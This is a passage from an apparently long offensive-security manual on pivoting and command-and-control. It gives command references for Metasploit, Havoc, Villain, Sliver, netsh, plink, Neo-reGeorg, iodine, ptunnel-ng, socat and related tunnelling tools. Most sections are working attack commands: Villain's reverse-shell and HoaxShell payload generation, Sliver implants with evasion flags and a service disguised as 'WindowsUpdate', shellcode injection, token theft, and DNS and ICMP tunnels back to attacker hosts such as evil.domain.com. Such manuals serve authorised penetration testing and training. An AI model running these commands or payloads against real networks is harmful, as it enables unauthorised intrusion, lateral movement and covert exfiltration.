msf post(autoroute) > set SUBNET 10.10.10.0
msf post(autoroute) > set NETMASK 255.255.255.0   # dotted-quad only; "/24" fails option validation
msf post(autoroute) > run

# Manual routing (`route add` takes a dotted-quad netmask or CIDR, e.g. 10.10.10.0/24 1)
msf > route add 10.10.10.0 255.255.255.0 1
msf > route print
msf > route get 10.10.10.5                      # "routes through: Session 1"
msf > route remove 10.10.10.0/24 1
msf > route flush

# Legacy (deprecated) Meterpreter script
meterpreter > run autoroute -s 172.16.0.0/16
meterpreter > run autoroute -p
```

### 5.2 SOCKS Proxy for External Tools

```text
msf > use auxiliary/server/socks_proxy
msf auxiliary(server/socks_proxy) > set VERSION 5         # 4a or 5; USERNAME/PASSWORD only apply to 5
msf auxiliary(server/socks_proxy) > set SRVHOST 127.0.0.1
msf auxiliary(server/socks_proxy) > set SRVPORT 1080
msf auxiliary(server/socks_proxy) > set USERNAME user
msf auxiliary(server/socks_proxy) > set PASSWORD pass
msf auxiliary(server/socks_proxy) > run -j
msf > jobs -k 0
```

```bash
# /etc/proxychains.conf — last line of [ProxyList]
socks5 127.0.0.1 1080
```

ICMP and UDP cannot traverse the SOCKS proxy, so scans must be TCP connect scans:

```bash
proxychains4 nmap -n -sT -sV -Pn -p 22,80,443,445,3389 10.10.10.0/24
```

### 5.3 Port Forwarding (Legacy but Functional)

```text
meterpreter > portfwd add -l 3389 -p 3389 -r 10.10.10.10
meterpreter > portfwd add -L 127.0.0.1 -l 8080 -p 80 -r 192.168.1.100
meterpreter > portfwd add -R -l 4444 -L 172.20.97.73 -p 9093     # reverse: the pivot listens on 9093
meterpreter > portfwd list
meterpreter > portfwd delete -l 3389                             # or delete -i <index>
meterpreter > portfwd flush
```

### 5.4 SMB Named-Pipe Pivoting

Windows Meterpreter can chain sessions over SMB named pipes, which keeps traffic inside the LAN segment between the pivot and the target. `pivot add` creates the pipe listener on the pivot, so no handler is needed on the attacker side:

```text
# On the pivot session: create the pipe listener bound to the pivot's internal address
meterpreter > pivot add -t pipe -l 169.254.16.221 -n msf-pipe -a x64 -p windows
meterpreter > pivot list

# Generate the second-stage payload that calls back through the pipe (no handler needed)
msf > use payload/windows/x64/meterpreter/reverse_named_pipe
msf payload(windows/x64/meterpreter/reverse_named_pipe) > set PIPEHOST 169.254.16.221
msf payload(windows/x64/meterpreter/reverse_named_pipe) > set PIPENAME msf-pipe
msf payload(windows/x64/meterpreter/reverse_named_pipe) > generate -f exe -o revpipe.exe

# After execution on the target, session 2 opens "Pivot via" session 1 and can be autorouted in turn
```

### 5.5 Routing Metasploit Itself Through an External SOCKS Pivot

Modules can be pointed at a SOCKS server exposed by Sliver, Cobalt Strike, or any tool in this manual instead of a Metasploit session:

```text
msf > setg Proxies socks5:127.0.0.1:1080             # classic type:host:port form
msf > setg Proxies socks5h://127.0.0.1:1080          # socks5h = hostnames resolved by the proxy (2025+)
msf > setg ReverseAllowProxy true                    # let reverse handlers start with Proxies set; callbacks
                                                     # still go straight to LHOST, NOT through the proxy
msf > unsetg Proxies
msf > unsetg ReverseAllowProxy
```

## 6. Havoc C2: Archived Framework Reference

:::warning Archived upstream
The [HavocFramework/Havoc](https://github.com/HavocFramework/Havoc) repository was **archived by its owner on 20 February 2026** and is read-only, with no GitHub releases. It receives no security fixes, and the teamserver should be treated as untrusted on any engagement. Prefer Sliver, Mythic, or Villain for new work; this section documents the final `main` branch so that existing deployments can be understood and torn down.
:::

### 6.1 Deployment

Havoc never published binaries; both components are built from source with `make` (teamserver plus Qt client). Payloads are generated through the client's Payload tab or the Python API (`havoc-py`), not through a command-line generator.

```bash
git clone https://github.com/HavocFramework/Havoc
cd Havoc
make                                # ts-build + client-build
./havoc server --profile ./profiles/havoc.yaotl -v   # teamserver (or --default); refuses to start without a profile
./client/Havoc                      # operator client
```

### 6.2 Demon Pivoting Commands

Pivot and proxy commands are issued from a Demon session. SOCKS servers bind **on the teamserver**, not the client UI.

```text
# SOCKS5 proxy on the teamserver, relaying through this Demon
demon> socks add 4444
demon> socks list
demon> socks kill 4444
demon> socks clear

# Reverse port forward: the Demon listens on 0.0.0.0:8080; the teamserver connects to 192.157.0.1:4444
demon> rportfwd add 0.0.0.0 8080 192.157.0.1 4444
demon> rportfwd list
demon> rportfwd remove b4bbb42
demon> rportfwd clear

# Agent pivoting over SMB: connect a new Demon through a host running a pivot service
demon> pivot connect HOST-DC agent_6d6e
demon> pivot list
demon> pivot disconnect 64656d6e
```

### 6.3 Session Housekeeping

```text
demon> sleep 10 20                          # delay in seconds, optional jitter
demon> checkin
demon> config killdate 2026-12-31 23:59:59
demon> config workinghours 8:30-19:00
demon> config inject.spawn64 C:\Windows\System32\rundll32.exe
demon> token steal 1337
demon> token impersonate 0
demon> shellcode inject x64 1337 /tmp/rev_shell.x64.bin
demon> dotnet inline-execute /tmp/Seatbelt.exe -group=all -full
demon> exit thread
```

## 7. Villain Framework: Collaborative C2 with Session Sharing

:::note
Commands verified against Villain 2.2.1 ([Usage Guide](https://github.com/t3l3machus/Villain/blob/main/Usage_Guide.md)). Villain is developed and tested on Kali Linux and must run as root. The `conptyshell` command needs `gnome-terminal`.
:::

Villain is a high-level stage 0/1 C2 that handles multiple reverse TCP and HoaxShell-based shells, enhances them with utilities, and shares them among connected sibling servers. It has no native SOCKS or port-forward feature — pair it with Chisel, Ligolo-ng, or Sliver for pivoting once a shell exists.

### 7.1 Installation and Startup

```bash
sudo apt install villain
git clone https://github.com/t3l3machus/Villain && cd Villain && pip3 install -r requirements.txt
sudo apt install gnome-terminal

sudo villain                         # defaults: team server 6501, HoaxShell 8080, reverse TCP 4443, file smuggler 8888
sudo villain -p 6501 -x 8080 -n 4443 -f 8888
sudo villain -c cert.pem -k key.pem   # HoaxShell over HTTPS (listener moves to 443)
sudo villain -q                       # no banner
sudo villain -i                       # accept sibling connections without a verification prompt
sudo villain -u                       # self-update from GitHub
```

### 7.2 Payload Generation with Templates

Since 2.0 the `generate` command uses editable templates stored in `Core/payload_templates/<OS>/<HANDLER>/`. Tab completion lists the valid combinations.

```text
generate payload=<OS_TYPE>/<HANDLER>/<PAYLOAD_TEMPLATE> lhost=<IP or INTERFACE> [ obfuscate ] [ encode ]

Villain > generate payload=windows/reverse_tcp/powershell lhost=eth0 encode
Villain > generate payload=windows/hoaxshell/powershell_iex_https lhost=eth0
Villain > generate payload=linux/reverse_tcp/python3 lhost=10.10.10.1
Villain > generate payload=linux/hoaxshell/sh_curl lhost=eth0 obfuscate
Villain > generate payload=windows/reverse_tcp/powershell      # template info only

Villain > backdoors        # session, shell, and listener types
Villain > sessions         # active shells
Villain > sockets          # Villain's own listening services
Villain > id               # server unique ID
```

Built-in templates: `windows/reverse_tcp/{powershell, powershell_v2, python3}`, `windows/hoaxshell/{powershell_iex, powershell_outfile, cmd_curl, ...}` (each with an `_https` variant), `linux/reverse_tcp/{bash_read_line, python3, python3_v2, awk_rshell, perl_no_sh, php_passthru, php_popen, php_proc_open, ruby, ruby_no_sh}`, `linux/hoaxshell/{sh_curl, sh_curl_https}`. Replace the Windows templates with your own obfuscated versions for AV evasion; `_https` templates require starting Villain with `-c`/`-k`. Reverse TCP shells are the more stable transport.

### 7.3 Session Interaction

```text
Villain > sessions                     # session IDs look like a1b2c3-d4e5f6-789abc
Villain > shell a1b2c3-d4e5f6-789abc
Villain > alias dc01 a1b2c3-d4e5f6-789abc   # alias instead of the session ID
Villain > shell dc01

shell > whoami
shell > ipconfig /all
shell > upload /tmp/tool.exe C:\Windows\Temp\tool.exe
shell > inject /tmp/script.ps1         # fileless execution via the HTTP file smuggler
shell > exit                           # Ctrl+C also returns to the main prompt

Villain > conptyshell eth0 4445 <SESSION-ID>   # fully interactive PowerShell in a new terminal
Villain > repair <SESSION-ID> hostname DC01     # fix a mis-parsed session attribute
Villain > kill <SESSION-ID>
# "exec" is deprecated: it only prints that it was renamed to "inject" and runs nothing
Villain > cmdinspector off             # toggle the command sanity checker
```

### 7.4 Collaborative Features and Sibling Servers

```text
Villain > connect 192.168.1.200 6501   # <IP> <TEAM SERVER PORT> of the other instance
Villain > siblings                      # connected sibling servers
Villain > #Team message here            # lines starting with "#" broadcast to siblings
Villain > redirectors                   # list automatically created session redirectors
Villain > redirectors pop <REDIRECTOR ID>
Villain > threads                       # thread limiter status

Villain > flee                          # quit without killing sessions (HoaxShell sessions re-attach later)
Villain > purge                         # delete stored implant/session metadata
Villain > exit                          # kill self-owned sessions and quit
```

## 8. Sliver Framework: Go-Based C2 with Advanced Pivoting

:::note
Commands verified against Sliver 1.7.9 (`sliver-server_linux-amd64`, `sliver-client_linux-amd64` naming on the [releases page](https://github.com/BishopFox/sliver/releases)). Pivots, SOCKS, and port forwards require **session** implants — beacons cannot pivot.
:::

Sliver is an open-source, cross-platform C2 framework written in Go. Implants support mTLS, WireGuard, HTTP(S), DNS, named-pipe, and TCP-pivot transports, can be stacked on a single implant, and can be wired into multi-hop pivot chains.

### 8.1 Server Setup and Multiplayer

```bash
wget https://github.com/BishopFox/sliver/releases/download/v1.7.9/sliver-server_linux-amd64
chmod +x sliver-server_linux-amd64
sudo ./sliver-server_linux-amd64                      # interactive console
sudo ./sliver-server_linux-amd64 daemon                # headless; write your own systemd unit (or use the install script) to persist it

# Every client, even on the same host, needs an operator config
sudo ./sliver-server_linux-amd64 operator --name octopus --lhost 10.10.10.1 --permissions all --save octopus.cfg
./sliver-client_linux-amd64 --config octopus.cfg
```

### 8.2 Listener Configuration

```text
sliver > mtls --lhost 10.10.10.1 --lport 8888
sliver > wg --lhost 10.10.10.1 --lport 53 --nport 8888 --key-port 1337      # UDP 53, key exchange 1337, comms 8888
sliver > http --domain www.example.com --lhost 10.10.10.1 --lport 80 --website decoy
sliver > https --domain secure.example.com --lhost 10.10.10.1 --lport 443 --disable-otp
sliver > dns --domains example.com --lhost 10.10.10.1
sliver > jobs
sliver > jobs -k 1
```

### 8.3 Implant Generation

```text
# Session implant (interactive — required for pivoting)
sliver > generate --mtls c2.example.com:8888 --os windows --arch amd64 --format exe --save /tmp/

# Evasion and symbol obfuscation
sliver > generate --http https://c2.example.com --os windows --arch amd64 --skip-symbols --evasion

# Stacked C2 with a connection strategy (r = random, rd = random domain, s = sequential)
sliver > generate --mtls a.example.com,b.example.com --http x.example.com --dns ns.example.com --strategy rd --os linux --arch amd64

# Execution limits: the implant exits if a limit is not met. Canaries: unobfuscated domains that
# alert you (through a DNS listener) when an analyst or sandbox resolves them. Dates are RFC 3339.
sliver > generate --mtls c2.example.com --canary canary.example.com --limit-datetime 2026-12-31T23:59:59Z --limit-username Administrator --limit-hostname DC01 --limit-domainjoined

# Shellcode with encoders and Donut options
sliver > generate --mtls c2.example.com --os windows --arch amd64 --format shellcode --shellcode-encoder <name> --shellcode-compress --shellcode-entropy 3

# Beacon (check-in interval, lower and slower than sessions)
sliver > generate beacon --mtls c2.example.com --os windows --arch amd64 --seconds 60 --jitter 30 --days 0 --hours 0 --minutes 0

# Formats: exe, shared (DLL), service, shellcode, archive
sliver > generate --mtls c2.example.com --os windows --format service --service-name WindowsUpdate
```

Profiles, staging, and the Armory:

```text
sliver > profiles new --format service --skip-symbols --mtls 1.2.3.4 win-svc64      # interactive profile builder
sliver > profiles new --format shellcode --mtls 1.2.3.4 --skip-symbols windows-shellcode
sliver > profiles generate win-svc64 --save /tmp/
sliver > profiles stage windows-shellcode --prepend-size --compress gzip --aes-encrypt-key <32-byte-key> --aes-encrypt-iv <16-byte-iv>
sliver > stage-listener --url tcp://1.2.3.4:8080 --profile windows-shellcode
sliver > implants                                   # list builds; implants rm <name>
sliver > armory                                     # browse extensions; armory install <name>
```

HTTP C2 profiles:

```text
sliver > c2profiles
sliver > c2profiles --name default                  # the only built-in profile
sliver > c2profiles generate --file urls.txt --name corp-iis --template default --import
sliver > c2profiles import --name custom --file profile.json --overwrite
sliver > generate --http https://c2.example.com --c2profile corp-iis --os windows --format exe
```

### 8.4 Pivoting and Network Tunneling

```text
sliver > use a2615359                              # session/beacon ID prefix (names don't match); bare "use" opens a picker
sliver (NAME) > ifconfig

# In-band SOCKS5 on the client (127.0.0.1:1081 by default)
sliver (NAME) > socks5 start --host 127.0.0.1 --port 1081
sliver (NAME) > socks5 start --user operator      # random password printed once; credentials are recoverable from implant memory
sliver > socks5
sliver (NAME) > socks5 stop --id 1

# Local and reverse port forwards
sliver (NAME) > portfwd add --remote 192.168.2.100:3389 --bind 127.0.0.1:3389
sliver (NAME) > portfwd
sliver (NAME) > portfwd rm --id 1
sliver (NAME) > rportfwd add --remote 127.0.0.1:4444 --bind 0.0.0.0:8080    # implant listens on 8080; the Sliver server dials 127.0.0.1:4444
sliver (NAME) > rportfwd
sliver (NAME) > rportfwd rm --id 1

# Pivot listeners served by the implant
sliver (NAME) > pivots tcp --bind 10.10.10.100 --lport 9415
sliver (NAME) > pivots named-pipe --bind msf-pipe --allow-all
sliver (NAME) > pivots
sliver (NAME) > pivots details --id 1
sliver (NAME) > pivots graph
sliver (NAME) > pivots stop --id 1

# Generate an implant that calls back through the pivot listener
sliver > generate --tcp-pivot 10.10.10.100:9415 --os windows --format exe --save .
sliver > generate --named-pipe DC01/pipe/msf-pipe --os windows --format exe   # <host>/pipe/<name>; unquoted backslashes are stripped
```

### 8.5 WireGuard Implants and Helpers

A WireGuard implant joins a WireGuard network that operators can also join with `wg-config`. That network does not route into the target subnet: you reach targets through `wg-portfwd` and `wg-socks`, which listen on the implant's 100.64.x.x tunnel address.

```text
sliver > wg --lhost 10.10.10.1 --lport 51820
sliver > generate --wg 10.10.10.1:51820 --os linux --arch amd64 --save /tmp/
sliver > wg-config --save sliver-wg.conf          # operator-side WireGuard peer configuration
sed -i 's/^Endpoint = .*/Endpoint = 10.10.10.1:51820/' sliver-wg.conf   # wg-config leaves a placeholder Endpoint
sudo install -m 600 sliver-wg.conf /etc/wireguard/sliver-wg.conf && sudo wg-quick up sliver-wg

sliver (NAME) > wg-portfwd add --bind 1080 --remote 10.10.10.5:445
sliver (NAME) > wg-portfwd
sliver (NAME) > wg-portfwd rm 0
sliver (NAME) > wg-socks start --bind 3090        # SOCKS5 on the WireGuard interface
sliver (NAME) > wg-socks
sliver (NAME) > wg-socks stop 0
```

### 8.6 Beacon and Task Management

```text
sliver > beacons
sliver > beacons --interact <beacon-id>            # or use <beacon-id>
sliver (BEACON) > tasks
sliver (BEACON) > tasks fetch <task-id>
sliver (BEACON) > tasks cancel <task-id>
sliver (BEACON) > reconfig --beacon-interval 120s --beacon-jitter 30s    # Go durations: units required
sliver (BEACON) > reconfig --reconnect-interval 30s --c2-uri https://new.example.com
sliver (BEACON) > rename --name dc01-beacon
sliver > beacons watch
sliver > beacons prune --duration 24h
sliver > beacons rm                                  # interactive picker (a positional ID is ignored)
```

### 8.7 Lateral Movement and Post-Exploitation from a Session

```text
sliver (NAME) > execute whoami
sliver (NAME) > ssh bastion cat /etc/passwd        # one-off SSH via the implant (ssh-agent, -l for another user)
sliver (NAME) > psexec -d "Windows Update" -s WUpdate -p win-svc64 dc01.corp.local
sliver (NAME) > backdoor --profile windows-shellcode "c:\windows\system32\calc.exe"
sliver (NAME) > migrate --process-name explorer.exe
sliver (NAME) > execute-assembly /opt/tools/Seatbelt.exe -- -group=all       # "--" stops Sliver parsing the assembly's flags
sliver > armory install situational-awareness                              # BOFs install as named extension commands
sliver (NAME) > sa-whoami
sliver (NAME) > execute-assembly /opt/tools/SharpRDP.exe -- computername=10.10.10.5 command="calc.exe"
sliver (NAME) > make-token --domain CORP --username svc --password 'P@ss'
sliver (NAME) > impersonate 'CORP\backupsvc'                               # quote it: unquoted backslashes are stripped
sliver (NAME) > getsystem
sliver (NAME) > rev2self
sliver (NAME) > screenshot
sliver (NAME) > msf --lhost 10.10.10.1 --lport 8443 --payload meterpreter_reverse_https   # bridge to Metasploit
sliver (NAME) > msf-inject --pid 1234 --lhost 10.10.10.1 --lport 8443
```

:::note Extensions, not core commands
BOF/COFF tools, keylogging (`raw-keylogger`), and similar capabilities are **Armory extensions**, not built-in Sliver commands. Each BOF installs as its own named command (for example `sa-whoami` from the `situational-awareness` bundle) and runs on the COFF loader; there is no core `inline-execute` command. Run `armory` and install them per server.
:::

### 8.8 Multi-Hop Pivot Chains

Pivots can be arbitrarily nested, allowing traffic to route through multiple compromised hosts:

```text
# Hop 1
sliver > use <hop1-id-prefix>
sliver (NAME) > pivots tcp --bind 10.10.10.100 --lport 9415
sliver > generate --tcp-pivot 10.10.10.100:9415 --os windows --format exe --name hop2 --save .

# Hop 2 — after the hop2 implant connects, pivot again from it (take its ID from "sessions")
sliver > use <hop2-id-prefix>
sliver (HOP2) > pivots tcp --bind 172.16.1.50 --lport 9415
sliver > generate --tcp-pivot 172.16.1.50:9415 --os windows --format exe --name hop3 --save .
sliver (HOP2) > pivots graph

# Result: Sliver server → session 1 → hop2 → hop3
```

## 9. Windows-Specific Pivoting Tools

:::note
These sections assume you have administrative privileges on the Windows host where required. Substitute IP addresses, ports, usernames, and file paths as required by your target environment.
:::

### 9.1 Netsh Port Proxy

Windows netsh provides native port forwarding without additional tools (MITRE ATT&CK [T1090](https://attack.mitre.org/techniques/T1090/) — Proxy). The IP Helper service (`iphlpsvc`) must be running.

```cmd
:: Add a port forwarding rule
netsh interface portproxy add v4tov4 listenport=8080 listenaddress=127.0.0.1 connectport=80 connectaddress=192.168.1.100

:: Forward RDP through the pivot (not on 3389 if the pivot runs RDP itself: the port is already bound)
netsh interface portproxy add v4tov4 listenport=13389 listenaddress=0.0.0.0 connectport=3389 connectaddress=10.10.10.10

:: IPv6 listener to IPv4 target
netsh interface portproxy add v6tov4 listenport=8080 listenaddress=:: connectport=80 connectaddress=192.168.1.100

:: Show all port forwarding rules
netsh interface portproxy show all

:: Delete a specific rule
netsh interface portproxy delete v4tov4 listenport=8080 listenaddress=127.0.0.1

:: Reset all port forwarding rules
netsh interface portproxy reset
```

:::warning Persistent State
`netsh interface portproxy` rules **survive reboots** — they are stored in the registry under `HKLM\SYSTEM\CurrentControlSet\Services\PortProxy`. Clean up after your engagement:
```cmd
netsh interface portproxy reset
```
or remove individual rules with `netsh interface portproxy delete v4tov4 listenport=<port> listenaddress=<addr>`.
:::

### 9.2 Plink (PuTTY Link) 0.85

Plink provides command-line SSH connectivity for Windows environments; the key flags are `-D`, `-L`, `-R`, `-N`, `-nc`, `-proxycmd`, and `-share` (connection sharing).

```cmd
:: Basic SOCKS proxy establishment
plink.exe -ssh -D 9050 user@pivot_host

:: Local port forwarding
plink.exe -ssh -L 8080:192.168.1.100:80 user@pivot_host

:: Remote port forwarding
plink.exe -ssh -R 8080:127.0.0.1:80 user@pivot_host

:: Background execution with key authentication, no interactive prompts
plink.exe -ssh -batch -i private_key.ppk -hostkey "SHA256:xxxx" -N -D 9050 user@pivot_host

:: Multiple port forwards
plink.exe -ssh -L 3389:192.168.1.101:3389 -L 445:192.168.1.102:445 user@pivot_host

:: Saved session by name
plink.exe -load "pivot_session" -D 9050 -N

:: Plink as a ProxyCommand (std-in/std-out tunnel) and as a proxy client
plink.exe -nc %host:%port user@jump
plink.exe -proxycmd "connect.exe -H proxy:8080 %host %port" user@target

:: -share lets later plink/PuTTY processes reuse this SSH connection (forwards in one process already share it)
plink.exe -ssh -share -D 9050 -L 8080:192.168.1.100:80 user@pivot_host
```

### 9.3 PowerShell TCP Relay

When no binaries can be dropped, a minimal bidirectional relay can be written in pure PowerShell. It handles one connection at a time, which is sufficient for RDP, SSH, or a single web target.

```powershell
function Start-TcpRelay {
    param(
        [int]$LocalPort,
        [string]$RemoteHost,
        [int]$RemotePort
    )
    $listener = [System.Net.Sockets.TcpListener]::new([System.Net.IPAddress]::Loopback, $LocalPort)
    $listener.Start()
    Write-Host "Relaying 127.0.0.1:$LocalPort -> ${RemoteHost}:$RemotePort"
    while ($true) {
        $client = $listener.AcceptTcpClient()
        try   { $remote = [System.Net.Sockets.TcpClient]::new($RemoteHost, $RemotePort) }
        catch { $client.Close(); continue }
        $cs = $client.GetStream(); $rs = $remote.GetStream()
        $t1 = $cs.CopyToAsync($rs)
        $t2 = $rs.CopyToAsync($cs)
        [System.Threading.Tasks.Task]::WaitAny([System.Threading.Tasks.Task[]]@($t1, $t2)) | Out-Null
        $client.Close(); $remote.Close()
    }
}

Start-TcpRelay -LocalPort 13389 -RemoteHost 10.10.10.10 -RemotePort 3389
```

## 10. Cross-Platform and Exotic-Protocol Tunneling

:::note
All examples in this section assume you have downloaded or cloned the respective tool repositories and fulfilled their dependencies. Substitute IP addresses, script paths, and ports to fit your scenario.
:::

### 10.1 Neo-reGeorg: Web Application Tunneling (5.3.0)

Neo-reGeorg is the maintained successor to reGeorg (which is unmaintained and detectable). It generates obfuscated tunnel scripts for ASPX, ASHX, JSP, JSPX, PHP, and Go, encrypts traffic with a key, and exposes a local SOCKS5 proxy.

```bash
# Generate the tunnel scripts with a shared key (optionally disguise responses as a 404 page)
python3 neoreg.py generate -k <password> --file 404.html --httpcode 404
python3 neoreg.py generate -k <password> -T 'img=data:image/png;base64,NEOREGBODY&save=ok'   # custom request template

# Upload tunnel.php (or the matching platform) to the web root, then connect
python3 neoreg.py -k <password> -u http://target/tunnel.php
python3 neoreg.py -k <password> -u http://target/tunnel.aspx -l 127.0.0.1 -p 1080

# Authenticated or header-dependent targets
python3 neoreg.py -k <password> -u <url> -H 'Authorization: Basic xxxx' --cookie "session=abc123"

# Reach the target through a proxy, or spread requests over several tunnel URLs
python3 neoreg.py -k <password> -u <url> --proxy socks5://10.1.1.1:8080
python3 neoreg.py -k <password> -u <url_1> -u <url_2> -u <url_3>

# Plain port forwarding instead of SOCKS (127.0.0.1:1080 -> ip:port)
python3 neoreg.py -k <password> -u <url> -t 10.0.0.5:3389

# NTLM-authenticated web servers
python3 neoreg.py -k <password> -u <url> --ntlm-auth 'DOMAIN\USER:PASSWORD'
```

### 10.2 rpivot and reGeorg (Legacy)

Both projects are unmaintained (rpivot targets Python 2, reGeorg is superseded by Neo-reGeorg). Keep them only for environments where the newer client cannot run:

```bash
# rpivot — server (attacker) and client (pivot)
python server.py --server-port 9999 --server-ip 0.0.0.0 --proxy-port 9050
python client.py --server-ip attacker_ip --server-port 9999
# Through a corporate NTLM proxy (the only upstream-proxy mode the client supports)
python client.py --server-ip attacker_ip --server-port 9999 --ntlm-proxy-ip proxy_host --ntlm-proxy-port 8080 --domain CORP --username user --password pass

# reGeorg
python reGeorgSocksProxy.py -p 8080 -u http://target/tunnel.php
```

### 10.3 Stunnel: TLS Encryption Wrapper

Stunnel wraps arbitrary TCP protocols in TLS. A minimal pair:

```ini
# Server (inside the pivot network, wrapping a plaintext service)
[rdp]
accept = 443
connect = 10.10.10.10:3389
cert = /etc/stunnel/server.pem
key = /etc/stunnel/server.key

# Client (attacker side)
[rdp]
client = yes
accept = 127.0.0.1:13389
connect = pivot_ip:443
verifyChain = yes
CAfile = /etc/stunnel/ca.pem        # CA that signed server.pem
checkHost = pivot.example.com       # must match the server certificate
```

### 10.4 dnscat2 (Legacy)

:::note Legacy Tool
dnscat2 is unmaintained and its server is Ruby-based with known operational rough edges. By 2026, DNS-over-HTTPS (DoH) is enabled by default in most enterprise resolvers and DNS traffic is heavily analyzed at the boundary, which makes traditional DNS tunneling easier to flag. Prefer iodine for layer-3 DNS tunnels or HTTPS-based tunnels unless the environment specifically permits only legacy DNS.
:::

```bash
ruby dnscat2.rb evil.domain.com
./dnscat2 evil.domain.com
./dnscat2 --secret=password evil.domain.com
```

### 10.5 iodine: IP over DNS (0.9.1)

iodine is actively maintained again (0.9.1, November 2026) and provides a real layer-3 tunnel over DNS, giving a TUN interface on both ends. It needs a delegated subdomain: an `NS` record pointing the tunnel hostname at a host `A` record for the server.

```text
t1.mydomain.com.      IN NS   t1ns.mydomain.com.
t1ns.mydomain.com.    IN A    <server_public_ip>
```

```bash
# Server (attacker VPS): -f foreground, -c skip client IP check, -P shared password
sudo iodined -f -c -P secretpassword 192.168.99.1 t1.mydomain.com

# Client (pivot): receives 192.168.99.2 on a new tun device
sudo iodine -f -P secretpassword t1.mydomain.com

# Route a target subnet through the DNS tunnel
sudo ip route add 10.10.10.0/24 via 192.168.99.1

# Tune around broken DNS relays: cap the downstream fragment size, force query type and encoding
sudo iodine -f -P secretpassword -m 512 -T txt -O base32 t1.mydomain.com
# Server side: lower the tunnel MTU (default 1130) if large packets are dropped
sudo iodined -f -c -P secretpassword -m 1000 192.168.99.1 t1.mydomain.com

# DNS on a non-standard port (redirect port 53 to 5353 on the server)
sudo iodined -f -c -P secretpassword -p 5353 192.168.99.1 t1.mydomain.com
sudo iptables -t nat -A PREROUTING -i eth0 -p udp --dport 53 -j REDIRECT --to-port 5353
```

### 10.6 ptunnel-ng: TCP over ICMP (1.43)

ptunnel-ng tunnels TCP inside ICMP echo requests and replies, which is useful when only ping is permitted outbound. Throughput is modest and the far end must be reachable by ICMP.

```bash
# Server (attacker VPS) restricted to forwarding only to its own SSH daemon, with a password
sudo ptunnel-ng -r127.0.0.1 -R22 -P secretpassword -v 4
sudo ptunnel-ng --libpcap=eth0 -r127.0.0.1 -R22 -P secretpassword   # libpcap capture on eth0 when raw sockets are insufficient

# Client (pivot): listen locally on 2222 and exit at 127.0.0.1:22 on the server.
# -r and -R take optional arguments: attach the value (-r127.0.0.1) or it is silently ignored.
sudo ptunnel-ng -p proxy.example.com -l 2222 -r127.0.0.1 -R22 -P secretpassword
ssh -p 2222 -luser 127.0.0.1

# Change the magic value if an IDS/IPS is rewriting the default signature (-m); --udp and --unprivileged are also available
sudo ptunnel-ng -p proxy.example.com -l 2222 -r127.0.0.1 -R22 -m <magic> -P secretpassword
```

### 10.7 microsocks: Minimal SOCKS5 Server (1.0.5)

microsocks is a tiny (under 50 KB when statically linked against musl) multithreaded SOCKS5 server for pivots where SSH is unavailable. It supports IPv4, IPv6, and DNS, with optional user/password authentication.

```bash
# Loopback only, no auth
microsocks -i 127.0.0.1 -p 1080 &

# Authenticated, quiet, bound on all interfaces
microsocks -i 0.0.0.0 -p 1080 -u user -P 'pass' -q

# Auth-once mode: after one authenticated connection the source IP is whitelisted
microsocks -i 0.0.0.0 -p 1080 -u user -P pass -1
curl --socks5 user:pass@127.0.0.1:1080 http://example.com

# IP whitelist: listed IPs skip auth. -w requires -u/-P, so set credentials nobody can guess
microsocks -p 1080 -u "$(openssl rand -hex 8)" -P "$(openssl rand -hex 16)" -w 127.0.0.1,10.10.10.1
```

Expose it to the attacker by chaining with any reverse tool in this manual (for example a Chisel `R:1080:127.0.0.1:1080` remote or an `ssh -R 1080:127.0.0.1:1080` forward).

## 11. Socat and Ncat: Network Relays

:::note
Socat must be installed on both source and destination hosts. Replace port numbers, interface addresses, and file paths as needed for your environment.
:::

### 11.1 Basic Relay Configurations

```bash
# TCP port forwarding
socat TCP-LISTEN:8080,fork TCP:internal_server:80

# Restrict who may connect and how many children may spawn
socat TCP-LISTEN:8080,fork,range=127.0.0.1/32,max-children=10 TCP:internal_server:80

# UDP relay
socat UDP-LISTEN:53,fork UDP:dns_server:53

# TCP to UDP conversion
socat TCP-LISTEN:53,fork UDP:dns_server:53

# Bidirectional relay with debug logging
socat -d -d TCP-LISTEN:8080,fork TCP:internal_server:80

# Inactivity timeout on both ends (seconds)
socat -T 60 TCP-LISTEN:8080,fork TCP:internal_server:80
```

### 11.2 Encrypted Tunneling

```bash
# TLS server (verify=0: by default the listener demands a client certificate)
socat OPENSSL-LISTEN:443,cert=server.pem,verify=0,fork TCP:internal_server:80

# TLS client
socat TCP-LISTEN:8080,fork OPENSSL:server:443,verify=0

# Mutual TLS
socat OPENSSL-LISTEN:443,cert=server.pem,cafile=ca.pem,fork TCP:internal_server:80
socat TCP-LISTEN:8080,fork OPENSSL:server:443,cert=client.pem,cafile=ca.pem,verify=1

# TLS 1.2+ only
socat OPENSSL-LISTEN:443,cert=server.pem,verify=0,fork,min-proto-version=TLS1.2 TCP:internal_server:80
```

### 11.3 Advanced Socat Implementations

```bash
# HTTP CONNECT proxy relay
socat TCP-LISTEN:8080,fork PROXY:proxy_server:internal_host:80,proxyport=3128

# SOCKS4 / SOCKS5 relay
socat TCP-LISTEN:8080,fork SOCKS4:socks_server:internal_host:80,socksport=1080
socat TCP-LISTEN:8080,fork SOCKS5:socks_server:internal_host:80,socksport=1080

# Unix socket relay (expose a local service socket over TCP)
socat TCP-LISTEN:8080,fork UNIX-CONNECT:/var/run/service.sock

# Serial port tunneling
socat TCP-LISTEN:2001,fork /dev/ttyS0,rawer,echo=0
```

### 11.4 Ncat Quick Relays

```bash
# Ncat as a one-line relay on the pivot (keep-open handles sequential clients)
ncat -lk 8080 --sh-exec "ncat 10.10.10.5 80" --allow 10.10.10.1

# Ncat as a proxy client
ncat --proxy proxy_host:8080 --proxy-type http target_host 80
ncat --proxy socks_host:1080 --proxy-type socks5 target_host 80
```

## 12. Proxychains-ng: Transparent Proxy Integration

:::note
Verified against proxychains-ng 4.18. The binary is `proxychains4`; the legacy `proxychains` name may point to the unmaintained 3.1 code base on older distributions, so prefer the `-ng` build.
:::

Proxychains-ng hooks libc network calls in dynamically linked programs through `LD_PRELOAD` and redirects TCP connections through SOCKS4a/5 or HTTP proxies. It is a hack by design: statically linked binaries, raw sockets, UDP, and ICMP are not supported.

### 12.1 Configuration

```bash
# Lookup order: $PROXYCHAINS_CONF_FILE or -f, ./proxychains.conf, ~/.proxychains/proxychains.conf,
# $SYSCONFDIR/proxychains.conf, /etc/proxychains.conf (Debian/Kali packages use /etc/proxychains4.conf)
strict_chain            # or dynamic_chain, round_robin_chain, random_chain (+ chain_len)
quiet_mode              # suppress library output
proxy_dns               # resolve through the proxy (socks5h semantics); proxy_dns_old / proxy_dns_daemon are alternatives
